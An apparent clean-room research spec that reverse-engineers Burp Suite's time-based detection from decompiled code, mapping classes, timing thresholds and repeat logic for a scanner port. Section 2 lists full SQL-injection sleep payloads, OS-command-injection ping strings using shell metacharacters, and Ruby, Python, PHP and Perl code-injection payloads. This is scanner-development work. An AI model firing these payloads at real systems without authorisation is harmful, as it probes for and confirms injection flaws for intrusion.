# Burp time-based scanner detection: clean-room research spec

Status: research only. Nothing in this file is committed. Written 2026-12-10 for the WebProbe timing-engine port (owner lifted the no-timing rule on 2026-12-10).

Tags used throughout: **[O]** observed (class and method named; decrypted strings or runtime-extracted values), **[I]** inferred (my reading of intent; not proven by a single line of code).

## 0. Provenance and caveats

- [O] The decompiled tree at `/root/burp-re/out/deobf_merged/burp/` is **build 51467**, not 52685. `/root/burp-re/SOURCE-OF-TRUTH.md` lines 22-23 say so: decompiled jar `/root/burp-re/in/burpsuite.jar` = 51467, installed `/opt/BurpSuite/burpsuite.jar` = 52685. In 52685 the obfuscated names differ (`burp.Zwj_`, `burp.Zse1`, `burp.Zg3d`, `burp.Zhao` are absent from the installed jar; `burp.Zm4e` and `burp.Zuwi` exist but are tiny stubs). Every class name below is a 51467 name. The constants were not re-checked against 52685. A one-off spot check of 52685 (delay 20 s, ratio 0.75, repeat counts) is a cheap follow-up before the port is declared exact.
- [x] Spot check done 2026-12-11 (`qa/burp-captures-2026-12-11/timing-spot-check/`), black-box on 52685 (2026.7.3) and 2026.11.3. Confirmed: a 20 s attack with a 0 s control; at Normal accuracy one attack, then 3 control/attack pairs; a 19.2 s answer is reported and an 18.8 s one is not (the "delay - 1 s" floor); and the Normal-speed unquoted MySQL, MSSQL and PostgreSQL payloads in the port's order. Not covered: the other speeds and accuracies, the ratio with a slow baseline, and the OS ping schedule.
- Method. (a) Read the Vineflower/CFR output and, where it failed to decompile (`Zwj_.Zq`, `Zwj_.Zl`, `Zwj_.ZP`, `Zppj.Zt`, `Zm4e.ZC`), the `javap -c` bytecode. (b) Decrypted strings: `map_merged.tsv` where it has the class; otherwise by calling the jar's own static string decryptor and, for the payload lists, by constructing the jar's own list builders (`new Zm4e(speed).ZC()` and the equivalents) and printing the resulting objects (payload text, class, issue type, flag). Scratch programs are in `/tmp/dec` only. No Burp code is copied; the behaviour is described in my own words and the payload strings are data.
- Display note: where this file shows an ampersand it is a plain `&`. Payload strings are JSON-quoted in the code blocks so that leading and trailing spaces (for example `" and (select ... )-- "`) and the newline payload are unambiguous.
- Opaque predicates: classes carry static counters (`Zplm.Zn/ZD/Za`, `Zuwu.ZH/Zr/Zq`, `Zwvy.Zy/Zd`, `Zhao.Zh/ZY`, `Zrop.ZlM` checks) that only exist to defeat decompilers. They do not affect behaviour and are ignored here. [O]

## 1. Class map

| Class | Role | Evidence |
|---|---|---|
| `Zwj_` | The timing engine. One instance per (audit item, insertion point). Holds the payload source (`Zxbc`), the issue source (`Zs0c`), the probe sender (`Zuwi`), baseline ms (`ZQ`), accuracy (`Zj`), and an "ignore applicability" flag (`Zw`). Public entry points: `ZH`/`ZI`/`ZO` (MySQL, MSSQL, PostgreSQL), `ZJ` and `Zq` (code injection), `Zh` (OS command). | [O] constructor `Zwj_(Zehl,Zin1,long,Zgx0,Zggx,Zsv7)`; `ZH` calls `ZP(ZM.Zk(),...)`, `ZI` calls `ZM.Zi()`, `ZO` calls `ZM.Zp()`, `Zh` calls `Zl(0, ZM.Zg(), Zse1.Ze)`. |
| `Zuwi` | One timed probe. Takes (payload, schedule entry `Ziwr`, encoding flags `n`); substitutes the delay, encodes, sends, measures. | [O] `Zuwi.Zi`: `payload.Zr.replace("%%", String.valueOf(ziwr.Zp().toSeconds()))`, then `Zw9s.Ze(text, n)`, then `Zhs.Zq` (String to bytes), then `new Zc3d(bytes, payload.ZL())` into the insertion point, sent with `Zs31.Zg().ZW(false).Zj(timeout)` where `timeout = ziwr.ZH(baselineDuration)`. The placeholder was decrypted by hand from the `<clinit>` ("|P", key 16) = `%%`. |
| `Ziwr` | One schedule entry: delay (`ZM`) and timeout offset (`ZZ`). `Zp()` = delay; `ZH(base)` = offset + base, with a guard. | [O] `Ziwr.ZH`: if sum < 0 or sum > 1 h (`ZL`) log "%d %d %d" (offset, base, sum ms; decrypted) and return 60 s (`ZP`). |
| `Zse1` | Pair of schedule entries: `Zh` = control (short), `ZR` = attack (long). Two constant instances: `Zm` (standard) and `Ze` (OS ping). | [O] static init: `ZB=0 s, Zp=20 s, Zg=2 s, ZH=1 s, ZL=21 s, Zn=Zp+Zg=22 s, Zw=ZL+Zg=23 s`; `Zm = (Ziwr(0,22), Ziwr(20,22))`; `Ze = (Ziwr(1,23), Ziwr(21,23))`. |
| `Zp0x` | Verdict on one probe: elapsed ms (`ZM`) and timed-out flag (`ZG`), plus its schedule entry. Two judgement methods. | [O] `Zp0x.ZL(baseline)`, `Zp0x.Zq(control)`. Elapsed comes from `Zhqp.ZO()` = `Zqj.ZO()` = `Zs8i.ZW()` (response-completed timer); timed-out = outcome `Zq1.TIMED_OUT` (`Zqj.ZF`). |
| `Zplm` | Result of one probe: request bytes (`ZP`), built request (`ZN`), response (`ZX`), verdict (`ZA`). `Zd()` = elapsed ms, or 0 when it timed out. | [O] `Zplm.Zd`. The 0 is what the issue text turns into "timed out". |
| `Zu15` | Tri-state outcome of a list scan: nothing found (singleton `Zt`), found and reportable (`ZJ(issue)`), found but the issue type is switched off (`Zi(issue)`, `Zp()` returns null). | [O] `Zu15`, `Zwj_.ZM`. |
| `Zuwu` | One payload: issue type + flag (`Zb3l ZY`), template text (`Zr`), issue builder (`Zbyj Zu`), context byte (`ZL()`), applicability test (`ZX(Zgx0)`). Three subclasses below. | [O] `Zuwu`. |
| `Zuwd` | "Unquoted-style" payload. Applies when the insertion point's base value is an integer or date-like. | [O] `Zuwd.ZX = ip.ZO() || ip.Zs()`. |
| `Zuwg` | "Quoted-style" payload. Applies when the base value is not an integer (or ctx byte is 0, which never occurs in the lists). | [O] `Zuwg.ZX = !ip.ZO() || ctx==0`. |
| `Zuwv` | Code-injection payload carrying a quote kind (`Zu35`: UNQUOTED, SINGLE_QUOTED, DOUBLE_QUOTED, INTERPOLATED) and the speed. Context byte = 0 for UNQUOTED else 1. Applies when value is not an integer or the payload is UNQUOTED. | [O] `Zuwv.ZL`, `Zuwv.ZX`. |
| `Zcw5` | Payload-source interface: `Zk` MySQL, `Zi` MSSQL, `Zp` PostgreSQL, `Zg` OS command, `ZU` unidentified code, `Z_` Ruby, `ZN` Python, `Zy` all languages, `ZQ(String)` confirmation variants of one generic payload. | [O] `Zcw5`, `Zbyb` (maps each to a builder), `Zxbc` (filters). |
| `Zbyb` | Plain implementation. `Zk` = `Zm4e.ZC`, `Zi` = `Zuyg.ZH`, `Zp` = `Zxpy.ZL`, `Zg` = `Zxom.ZQ`, `ZU` = `Zfhw.ZK`, `Z_` = `Zfhw.Zd`, `ZN` = `Zfhw.ZA`, `Zy` = `Zfhw.ZY`, `ZQ` = `Zfhw.Zz`. | [O] `Zbyb`. |
| `Zxbc` | Config-filtering decorator over `Zbyb`. SQL lists pass unfiltered. OS list only if (OS_COMMAND_INJECTION, TIME_BASED) is enabled. Unidentified list only if UNIDENTIFIED/RUBY/PERL code injection is enabled or (PHP, TIME_BASED) is. Language lists keep a payload when its (issue, flag) is enabled, or when UNIDENTIFIED_CODE_INJECTION is enabled and the issue is Python/Ruby/PHP/Perl. | [O] `Zxbc.Zg/ZU/ZS`. |
| `Zm4e`, `Zuyg`, `Zxpy` | MySQL, MSSQL, PostgreSQL time-based payload builders, driven by `Ze2s` prefix/suffix tables and the speed. | [O] `Zm4e.ZC` bytecode; runtime output in section 2. MSSQL string `waitfor delay'0:0:%%'--` in `map_merged.tsv` (Zuyg); PG strings in map (Zxpy). |
| `Zxom` | OS-command (ping) time-based builder. | [O] ping strings in `map_merged.tsv` (Zxom); runtime output in section 2. |
| `Zfhw` | Code-injection builders (Ruby, Python, PHP, Perl, unidentified) and the generic-to-typed mapping `Zz`. | [O] runtime output in section 2. |
| `Zs0c` | Remembers the most recent positive probe (`Zplm`) and turns it into an issue through the payload's `Zbyj`. | [O] `Zs0c.ZR/Zh/Zn`. |
| `Zbyj` impls | Issue builders: `Zuoz` and `Zxge` (SQL, arg = DB code), `Zwaw` (OS, arg = shell-metacharacter bit set), `Zewt` (unidentified code), `Zeel` (Ruby), `Zuu1` (Python), `Zpdw` (PHP), `Zbpb` (Perl). | [O] each `Zq` method. |
| `Zppj` | SQL injection check. Builds `Zwj_`, runs MySQL, MSSQL, PostgreSQL time-based after the error/boolean stages. | [O] `Zppj.<init>`, `Zppj.Zt`, `Zppj.Zj`. |
| `Zsn3` | Code-injection check (`APIP_CodeInjection`). Builds `Zwj_`; runs `Zq` or `ZJ`. | [O] `Zsn3.Zw`. |
| `Zx8l` | OS-command-injection check (`APIP_OsCommandInjection`). Echo-based first, then `Zwj_.Zh()`. | [O] `Zx8l.Zw` bytecode. |
| `Zwx_` | Per-issue "technique" flags the scan configuration can switch on or off. Timing-relevant members: TIME_BASED ("Time delays"), MYSQL_SPECIFIC ("MySQL specific"), MSSQL_SPECIFIC ("SQL Server specific"), POSTGRES_SPECIFIC ("PostgreSQL specific"), REQUEST_SMUGGLING_NORMAL, REQUEST_SMUGGLING_INTRUSIVE. ORACLE_SPECIFIC exists but Oracle has no timing payload. | [O] enum + strings in `map_merged.tsv`. |
| `Zsv7` | Audit speed FAST (10) / NORMAL (20) / THOROUGH (30). Selects payload list length. | [O] runtime dump. |
| `Zgnf` | Audit accuracy MINIMIZE_FALSE_NEGATIVES (10) / NORMAL (20) / MINIMIZE_FALSE_POSITIVES (30). Selects repeat count. | [O] runtime dump; `Zmbe`. |
| `Zw9s` | Payload encoding by flag bits (section 2.4). | [O] `Zw9s.Ze/Zi`. |
| `Zg3d` | HTTP request smuggling check (`APR_RequestSmuggling`). Timing detection variant "TIMEOUT". | [O] section 5. |
| `Zhao` | Client-side desync check (`APR_ClientSideDesync`). | [O] section 5. |

## 2. Payload lists

### 2.1 How a payload is used [O]

1. The template contains the two-character placeholder `%%`. `Zuwi.Zi` replaces **every** occurrence with the decimal whole-second delay of the schedule entry: `"0"` for the control, `"20"` for the attack (`"1"` and `"21"` for the OS schedule). No padding, no float, no unit suffix.
2. The text is encoded by `Zw9s.Ze(text, n)` (2.4), converted to bytes, wrapped as `Zc3d(bytes, ctx)`.
3. The insertion point turns `Zc3d` into a request. For the ordinary insertion point (`Ziqd`) ctx 1 means "keep the original value and append the payload after it", ctx 0 means "replace the value". The point's own encoder then runs (`Zsdz.ZV().Zg`): for a URL parameter that is URL-encoding of the payload [I: encoder body not read]. Nested points apply the parent encoding outward (see `D-11-insertion-points.md`).
4. Request options: redirects are not followed (`Zs31.ZW(false)` for timing probes; the ordinary error-stage probes pass true) [I: meaning of `ZW` taken from the call sites], timeout = offset + baseline (section 3).

### 2.2 Which payloads exist per speed [O, runtime]

Legend: speeds F=FAST, N=NORMAL, T=THOROUGH (a payload present at F is present at N and T). Class: `Zuwd` unquoted-style, `Zuwg` quoted-style. ctx = context byte. dbcode: 1 SQL Server, 3 MySQL, 4 PostgreSQL (decoded from the detail switch in `Zwv4.ZU`: 1 Microsoft SQL Server, 2 Oracle, 3 MySQL, 4 PostgreSQL, 5 Access, 6 DB2, 7 Informix). `Zuoz` and `Zxge` are two identical SQL issue builders (the duplicate is an artefact). meta-bits for OS: see 4.2.

The MySQL list is generated from the `Ze2s` prefix/suffix rows (FAST: ("",""), ("+","+"); NORMAL adds (" and ","-- "), (",",""); THOROUGH adds ("+","-- "), (")and ","-- "), ("))and ","-- ")). For each row the unquoted variant is `prefix + core + suffix`, the quoted variant is the same text started with a single quote; rows whose prefix starts with a comma produce only the quoted variant [O: `Zm4e.ZQ` startsWith(",")].

#### MySQL (`Zm4e.ZC`; core text `(select*from(select(sleep(%%)))a)`)

```text
FNT Zuwd ctx0 dbcode=3         "(select*from(select(sleep(%%)))a)"
FNT Zuwg ctx1 dbcode=3         "'(select*from(select(sleep(%%)))a)'"
FNT Zuwd ctx1 dbcode=3         "+(select*from(select(sleep(%%)))a)+"
FNT Zuwg ctx1 dbcode=3         "'+(select*from(select(sleep(%%)))a)+'"
NT  Zuwd ctx1 dbcode=3         " and (select*from(select(sleep(%%)))a)-- "
NT  Zuwg ctx1 dbcode=3         "' and (select*from(select(sleep(%%)))a)-- "
NT  Zuwg ctx1 dbcode=3         ",(select*from(select(sleep(%%)))a)"
T   Zuwd ctx1 dbcode=3         "+(select*from(select(sleep(%%)))a)-- "
T   Zuwg ctx1 dbcode=3         "'+(select*from(select(sleep(%%)))a)-- "
T   Zuwd ctx1 dbcode=3         ")and (select*from(select(sleep(%%)))a)-- "
T   Zuwg ctx1 dbcode=3         "')and (select*from(select(sleep(%%)))a)-- "
T   Zuwd ctx1 dbcode=3         "))and (select*from(select(sleep(%%)))a)-- "
T   Zuwg ctx1 dbcode=3         "'))and (select*from(select(sleep(%%)))a)-- "
```

#### Microsoft SQL Server (`Zuyg.ZH`)

```text
FNT Zuwd ctx1 dbcode=1         " waitfor delay'0:0:%%'--"
FNT Zuwg ctx1 dbcode=1         "' waitfor delay'0:0:%%'--"
FNT Zuwd ctx1 dbcode=1         ")waitfor delay'0:0:%%'--"
FNT Zuwg ctx1 dbcode=1         "')waitfor delay'0:0:%%'--"
NT  Zuwd ctx1 dbcode=1         ",0)waitfor delay'0:0:%%'--"
NT  Zuwg ctx1 dbcode=1         "',0)waitfor delay'0:0:%%'--"
T   Zuwd ctx1 dbcode=1         ",0,0)waitfor delay'0:0:%%'--"
T   Zuwg ctx1 dbcode=1         "',0,0)waitfor delay'0:0:%%'--"
T   Zuwd ctx1 dbcode=1         ",0,0,0)waitfor delay'0:0:%%'--"
T   Zuwg ctx1 dbcode=1         "',0,0,0)waitfor delay'0:0:%%'--"
```

#### PostgreSQL (`Zxpy.ZL`)

```text
FNT Zuwd ctx1 dbcode=4         "||pg_sleep(%%)--"
FNT Zuwg ctx1 dbcode=4         "'||pg_sleep(%%)--"
FNT Zuwd ctx1 dbcode=4         " AND pg_sleep(%%)--"
FNT Zuwg ctx1 dbcode=4         "' AND pg_sleep(%%)--"
FNT Zuwd ctx1 dbcode=4         ",''||pg_sleep(%%)--"
FNT Zuwg ctx1 dbcode=4         "',''||pg_sleep(%%)--"
NT  Zuwd ctx1 dbcode=4         ")AND pg_sleep(%%)--"
NT  Zuwg ctx1 dbcode=4         "')AND pg_sleep(%%)--"
NT  Zuwd ctx1 dbcode=4         ",0)AND pg_sleep(%%)--"
NT  Zuwg ctx1 dbcode=4         "',0)AND pg_sleep(%%)--"
T   Zuwd ctx1 dbcode=4         "))AND pg_sleep(%%)--"
T   Zuwg ctx1 dbcode=4         "'))AND pg_sleep(%%)--"
T   Zuwd ctx1 dbcode=4         ",0,0)AND pg_sleep(%%)--"
T   Zuwg ctx1 dbcode=4         "',0,0)AND pg_sleep(%%)--"
T   Zuwg ctx1 dbcode=4         "'||pg_sleep(%%)||'"
T   Zuwd ctx1 dbcode=4         "+nullif(0,pg_typeof(pg_sleep(%%)))"
```

#### OS command (`Zxom.ZQ`). All are `Zuwg` (quoted-style), so they are skipped for integer-valued insertion points. WebProbe tries them there too (#1831): a shell metacharacter works after a number as after a word, and it costs one request per payload (1, 6 or 9 a point by speed).

```text
FNT Zuwg ctx1 meta-bits=17  "|ping -n %% 127.0.0.1||`ping -c %% 127.0.0.1` #' |ping -n %% 127.0.0.1||`ping -c %% 127.0.0.1` #\\\" |ping -n %% 127.0.0.1"
NT  Zuwg ctx1 meta-bits=1  "|ping -c %% 127.0.0.1||x"
NT  Zuwg ctx1 meta-bits=2  "&ping -n %% 127.0.0.1&"
NT  Zuwg ctx1 meta-bits=1  "'|ping -c %% 127.0.0.1 #"
NT  Zuwg ctx1 meta-bits=1  "\"|ping -n %% 127.0.0.1 ||"
T   Zuwg ctx1 meta-bits=2  "&ping -c %% 127.0.0.1&"
T   Zuwg ctx1 meta-bits=8  "\nping -c %% 127.0.0.1\n"
T   Zuwg ctx1 meta-bits=32  "$(ping -c %% 127.0.0.1)"
```

#### Unidentified code (`Zfhw.ZK`)

```text
FNT UNIDENTIFIED_CODE_INJECTION INTERPOLATED ctx1              "{${sleep(%%)}}"
NT  UNIDENTIFIED_CODE_INJECTION SINGLE_QUOTED ctx1             "'.sleep(%%).'"
T   UNIDENTIFIED_CODE_INJECTION DOUBLE_QUOTED ctx1             "\".sleep(%%).\""
T   UNIDENTIFIED_CODE_INJECTION UNQUOTED ctx0                  "sleep(%%)"
```

#### Ruby (`Zfhw.Zd`) and Python (`Zfhw.ZA`)

```text
NT  RUBY_CODE_INJECTION SINGLE_QUOTED ctx1                     "'+sleep(%%.to_i)+'"
T   RUBY_CODE_INJECTION DOUBLE_QUOTED ctx1                     "\"+sleep(%%.to_i)+\""
```

```text
FNT PYTHON_CODE_INJECTION UNQUOTED ctx0                        "eval(compile('for x in range(1):\\n import time\\n time.sleep(%%)','a','single'))"
NT  PYTHON_CODE_INJECTION SINGLE_QUOTED ctx1                   "'+eval(compile('for x in range(1):\\n import time\\n time.sleep(%%)','a','single'))+'"
T   PYTHON_CODE_INJECTION DOUBLE_QUOTED ctx1                   "\"+eval(compile('for x in range(1):\\n import time\\n time.sleep(%%)','a','single'))+\""
```

#### All-language list (`Zfhw.ZY`, used by `Zwj_.ZJ`)

It is the Python list, then the Ruby list, then PHP, then Perl, in that order (FAST holds only the unquoted Python payload; NORMAL holds Python single-quoted, Python unquoted, Ruby single-quoted, PHP single-quoted, Perl single-quoted; THOROUGH holds all of them). PHP and Perl entries (the Python and Ruby ones repeat the tables above):

```text
NT  PHP_CODE_INJECTION/TIME_BASED SINGLE_QUOTED ctx1           "'.sleep(hexdec(dechex(%%))).'"
NT  PERL_CODE_INJECTION SINGLE_QUOTED ctx1                     "'.sleep(lc(%%)).'"
T   PHP_CODE_INJECTION/TIME_BASED UNQUOTED ctx0                "sleep(hexdec(dechex(%%)))"
T   PHP_CODE_INJECTION/TIME_BASED DOUBLE_QUOTED ctx1           "\".sleep(hexdec(dechex(%%))).\""
T   PERL_CODE_INJECTION UNQUOTED ctx0                          "sleep(lc(%%))"
T   PERL_CODE_INJECTION DOUBLE_QUOTED ctx1                     "\".sleep(lc(%%)).\""
```

Note: the PHP payloads carry the flag TIME_BASED (`Zb3l(PHP_CODE_INJECTION, TIME_BASED)`); every other payload has no flag (null).

#### Generic-to-typed confirmation variants (`Zfhw.Zz(String)`, reached through `Zcw5.ZQ`)

```text
F  in={${sleep(%%)}}   -> RUBY_CODE_INJECTION/null INTERPOLATED                "{${sleep(%%.to_i)}}"
F  in={${sleep(%%)}}   -> PHP_CODE_INJECTION/TIME_BASED INTERPOLATED           "{${sleep(hexdec(dechex(%%)))}}"
F  in={${sleep(%%)}}   -> PERL_CODE_INJECTION/null INTERPOLATED                "{${sleep(lc(%%))}}"
N  in='.sleep(%%).'    -> PHP_CODE_INJECTION/TIME_BASED SINGLE_QUOTED          "'.sleep(hexdec(dechex(%%))).'"
N  in='.sleep(%%).'    -> PERL_CODE_INJECTION/null SINGLE_QUOTED               "'.sleep(lc(%%)).'"
N  in={${sleep(%%)}}   -> RUBY_CODE_INJECTION/null INTERPOLATED                "{${sleep(%%.to_i)}}"
N  in={${sleep(%%)}}   -> PHP_CODE_INJECTION/TIME_BASED INTERPOLATED           "{${sleep(hexdec(dechex(%%)))}}"
N  in={${sleep(%%)}}   -> PERL_CODE_INJECTION/null INTERPOLATED                "{${sleep(lc(%%))}}"
T  in='.sleep(%%).'    -> PHP_CODE_INJECTION/TIME_BASED SINGLE_QUOTED          "'.sleep(hexdec(dechex(%%))).'"
T  in='.sleep(%%).'    -> PERL_CODE_INJECTION/null SINGLE_QUOTED               "'.sleep(lc(%%)).'"
T  in={${sleep(%%)}}   -> RUBY_CODE_INJECTION/null INTERPOLATED                "{${sleep(%%.to_i)}}"
T  in={${sleep(%%)}}   -> PHP_CODE_INJECTION/TIME_BASED INTERPOLATED           "{${sleep(hexdec(dechex(%%)))}}"
T  in={${sleep(%%)}}   -> PERL_CODE_INJECTION/null INTERPOLATED                "{${sleep(lc(%%))}}"
T  in=".sleep(%%)."    -> PHP_CODE_INJECTION/TIME_BASED DOUBLE_QUOTED          "\".sleep(hexdec(dechex(%%))).\""
T  in=".sleep(%%)."    -> PERL_CODE_INJECTION/null DOUBLE_QUOTED               "\".sleep(lc(%%)).\""
T  in=sleep(%%)        -> RUBY_CODE_INJECTION/null UNQUOTED                    "sleep(%%.to_i)"
T  in=sleep(%%)        -> PHP_CODE_INJECTION/TIME_BASED UNQUOTED               "sleep(hexdec(dechex(%%)))"
T  in=sleep(%%)        -> PERL_CODE_INJECTION/null UNQUOTED                    "sleep(lc(%%))"
```

For a generic payload with no typed variant at that speed (for example `'.sleep(%%).'` at FAST) the list is empty.

### 2.3 Applicability rules [O unless tagged]

- Value classification `Zrwg.Zv(value)`: integer if `Integer.parseInt` succeeds (`Zgx0.ZO`); date-like if it is an 8-character integer or matches `dddd-dd-dd` (`Zgx0.Zs`); JSON-looking otherwise if the content sniffer says JSON (`Zgx0.ZM`, not used by timing). The mapping of `Zgx0.ZO/Zs` to these booleans goes through `Ziqf`, `Zsdz`, `Zrwg` [O, three hops].
- `Zuwd` (unquoted) needs integer or date. `Zuwg` (quoted) needs "not integer". `Zuwv` (language) needs "not integer" or UNQUOTED. So an integer parameter is only ever tried with: all unquoted SQL payloads, and UNQUOTED language payloads (THOROUGH only). A string parameter is tried with all quoted SQL/OS/language payloads, never with unquoted SQL.
- The filter is skipped when `Zin1.Zf()` is true (`Zwj_.Zw`): `Za.Zrs() != null && Za.Zrs().ZWh().ZJr()`. [I: a flag of the audit item's source; the name suggests "forced insertion point", not resolved.]
- Speed per insertion point (`Zppj.Zn`, `Zsn3.ZY`, `Zx8l` same logic): THOROUGH if the configured speed is at least THOROUGH; else FAST if the point is a URL path folder (`PATH_FOLDER_PARAM`) or a header named `user-agent` or `referer` (case-insensitive); else the configured speed.
- Oracle: no timing payload. Oracle uses Collaborator (`Zxtl`, `Zhd2` with ORACLE_SPECIFIC under COLLABORATOR_BASED). [O `Zppj.Zt`]

### 2.4 Encoding rule `Zw9s.Ze(text, n)` [O]

`n` is a bit set. If `n & 1`: every character that is not a letter or digit (Unicode `isLetterOrDigit`) becomes `%` plus lowercase hex of the char, two digits (one digit gets a leading 0; more than two digits are truncated to the last two). Else if `n & 2`: a NUL character is prefixed. Else unchanged. Bit 1 wins if both are set. The detail text of a found SQL injection calls bit 1 "superfluous URL-encoding" (`%27` or `%2527` for the quote) and bit 2 "NULL byte before the blocked characters" (`Zwv4.Zj`). Bit 4 in that method is "backslash escaping" and is not produced by timing code.

Where `n` comes from [O]: `Zppj.Zt` calls `Zj(n)` with `n = Zpu4.Zq()`, the bitwise OR of `ZL()` over the issues already found at this insertion point by the earlier stages of the SQL check. With no earlier hit it is 0, so the first timing payload goes out raw. `Zsn3` takes the same `n` from the SQL stage result (`Zs6c.Zb`). `Zx8l` passes a fixed 0 (`Zl(0, ...)`). A timing issue itself reports flag 0 (`Zr2.ZL()` returns 0).

## 3. Detection algorithm

### 3.1 Constants [O]

| Constant | Value | Source |
|---|---|---|
| Placeholder | `%%` | `Zuwi` static init (decrypted) |
| Standard control delay | 0 s | `Zse1.ZB` -> `Zm.Zh` |
| Standard attack delay | 20 s | `Zse1.Zp` -> `Zm.ZR` |
| Standard timeout offset | 22 s (= 20 s + 2 s) | `Zse1.Zn` |
| OS control delay | 1 s | `Zse1.ZH` -> `Ze.Zh` |
| OS attack delay | 21 s | `Zse1.ZL` -> `Ze.ZR` |
| OS timeout offset | 23 s (= 21 s + 2 s) | `Zse1.Zw` |
| Per-probe timeout | offset + baseline ms | `Ziwr.ZH(Duration.ofMillis(baseline))` |
| Timeout guard | if sum < 0 or > 1 h: log and use 60 s | `Ziwr.ZL`, `Ziwr.ZP` |
| Delay ratio | 0.75 of the attack delay | `Zp0x.ZL`: `(int)(delayMs * 0.75)` |
| Absolute floor | elapsed > delayMs - 1000 | `Zp0x.ZL` |
| Repeats (pairs) | MINIMIZE_FALSE_NEGATIVES 2, NORMAL 3, MINIMIZE_FALSE_POSITIVES 6 | `Zwj_.ZO` switch over `Zmbe.ZK` (1, 2, else) |
| Baseline | `Zin1.ZK()[0]`: the first response-completed timer (ms) of the original request, read once when the check is built | `Zppj.<init>`, `Zsn3.Zw`, `Zx8l.Zw`; `Zin1.ZK` maps `ZB.Zz()` durations to ms |

Derived thresholds (standard, delay 20 s): attack must satisfy elapsed - reference >= 15000 ms and elapsed > 19000 ms. OS (delay 21 s): elapsed - reference >= 15750 ms (the cast truncates 15750) and elapsed > 20000 ms. [O arithmetic from the constants]

### 3.2 Judging one probe, in my words [O, `Zp0x`]

`delayed(attack, reference_ms)`:
1. If the attack probe timed out: true. No arithmetic.
2. Else true iff `attack.elapsed - reference_ms >= 0.75 * delay_ms` AND `attack.elapsed > delay_ms - 1000`.

`delayed_vs(attack, control)`: false if the control timed out; otherwise `delayed(attack, control.elapsed)`.

`reference_ms` is the stored baseline for the first probe and the control probe's own elapsed afterwards. The check is one-sided: nothing penalises a control that is itself slow except that the subtraction absorbs it.

### 3.3 Payload test `Zwj_.ZO` [O]

For one payload at one insertion point with encoding flags `n` and schedule `S` (control C, attack A):

1. Send A once (timeout = A.offset + baseline). If `!delayed(result, baseline)` return NO. (One request; this is the cheap reject that costs a normal round trip for a non-vulnerable target.)
2. Repeat R times (R = 2, 3 or 6 by accuracy): send C, send A (always in that order, fresh requests, no reuse of earlier results). If `!delayed_vs(A, C)` return NO immediately.
3. Remember the **first** A result as the evidence probe (`Zs0c.ZR`) and return YES.

Request cost of a payload that passes: 1 + 2R = 5, 7 or 13. A payload that fails step 1 costs 1.

There is no jitter, no random ordering, no different delay values and no zero-delay control in the first step. The confirmation is the **paired** control: delay 0 (or 1 for ping) versus delay 20 (or 21), repeated R times. Different delays in one test are only these two. [O]

### 3.4 List scan `Zwj_.Zl` and `Zwj_.ZP` [O]

For each payload in list order: skip it unless (`Zw` or `payload.ZX(ip)`); run 3.3; on YES build the issue via `Zs0c.Zh(payload)` (payload's `Zbyj` on the stored evidence probe); if the issue is null continue with the next payload; else stop. `Zl` wraps the issue in `Zu15` (reportable iff the (issue, flag) pair is enabled in the scan config); `ZP` (the SQL lists) returns the issue directly.

### 3.5 Orchestration per check [O unless tagged]

**SQL (`Zppj.Zt` -> `Zppj.Zj`).** Runs after the error-based stage (and the Oracle/MSSQL/MySQL Collaborator stages). Condition: (SQL_INJECTION, TIME_BASED) enabled. Then, in this order, only for databases whose flag is enabled: MySQL list (MYSQL_SPECIFIC), MSSQL list (MSSQL_SPECIFIC), PostgreSQL list (POSTGRES_SPECIFIC); the first non-null issue is the result. A new `Zuwi` is built per call with baseline `Zo.ZK()[0]`. There is no early exit if an earlier stage already found an issue; results are merged by `Zpu4` (keeps the highest-ranked evidence).

**Code injection (`Zsn3.Zw` -> `Zwj_.Zq` or `ZJ`).** The SQL stage result (`Zs6c`: `Zv` = any SQL finding, `Zb` = OR of encoding flags) is fetched first (it forces the SQL check to have run). If any SQL finding exists, only `ZJ(n)`: scan the all-language list with the standard schedule and report the first hit, if the issue is enabled. Otherwise `Zq(n)`:
1. Ruby list, then Python list, each via 3.4 with the standard schedule; first hit returns (null result means "found but disabled": stop, report nothing).
2. Unidentified list. For each payload passing 3.3: (a) `ZB`: for every confirmation variant from `Zfhw.Zz(payload)` (2.2) send C (0) then A (20) once; the first variant with `delayed_vs` is reported as the typed language issue (`Zs0c.Zh`). (b) If none confirms and UNIDENTIFIED_CODE_INJECTION is enabled, run an **SQL cross-check** before reporting the generic issue: if SQL time-based is off or none of the three database flags is on, run all three SQL lists (MSSQL, MySQL, PostgreSQL order) and suppress the code-injection finding if any of them hits; otherwise run only the SQL lists whose database flag is **off** (MySQL if MYSQL_SPECIFIC off, MSSQL if MSSQL_SPECIFIC off, PostgreSQL if POSTGRES_SPECIFIC off) and suppress on any hit. If nothing suppresses, report the unidentified issue from the stored probe. [O from `Zwj_.Zq` bytecode offsets 0d3-212; semantics of the guard: I]
3. End: null.

**OS command (`Zx8l.Zw`).** Echo-based first (OS_CMD_ECHO_BASED); independently, if (OS_COMMAND_INJECTION, TIME_BASED) is enabled, `Zwj_(...).Zh()`: OS list, `Zse1.Ze` schedule (1 s control, 21 s attack), `n = 0`. If both produce issues the timing issue is merged into the echo issue as extra evidence (`Zx8l.ZI`: `first.ZB(second)`); otherwise whichever exists is returned.

### 3.6 What makes it give up [O]

- First attack probe not delayed (3.3 step 1).
- Any control/attack pair with `delayed_vs` false, including a control that timed out (3.2).
- Payload not applicable to the insertion point (2.3), or issue type not enabled.
- Lists exhausted. There is no retry of a failed payload, no second baseline, no back-off.
- A stop request from the scanner (sender level, not in these classes).
- Timeouts: a timed-out attack counts as a hit; a timed-out control kills the payload; a connection failure is not a timeout (`Zqj.ZF` tests only TIMED_OUT) so it simply fails the arithmetic.

### 3.7 Things the engine does not do [O]

No statistical test, no median/min over repeats, no adaptive delay, no scaling by the baseline except the constant subtraction in the first probe and the timeout offset, no concurrency inside a payload test (probes are strictly sequential and every attack probe blocks for the full delay).

## 4. Issues raised

Severity and confidence are raw bytes in the `Zrh` constructor (`by3` severity, `by2` confidence, identity-mapped by `Zwjf.Zt/ZR`), converted by `Zgdu.Zh` (1 information, 2 low, 3 medium, 4 high) and `Zgdu.ZG` (1 tentative, 2 firm, 3 certain). [O]

| Family | Issue type (`Zcot`) | Variant byte | Severity | Confidence | Builder |
|---|---|---|---|---|---|
| SQL time-based | SQL_INJECTION ("SQL injection") | 8 (time-based), DB map entry = dbcode | 4 High | 2 Firm | `Zh8q.Zp` (10-arg) returns `Zr2` (`ZZ() = Zc0f.TIME_BASED`) |
| OS command time-based | OS_COMMAND_INJECTION ("OS command injection") | 1 | 4 High | 2 Firm | `Zwvy.ZJ` |
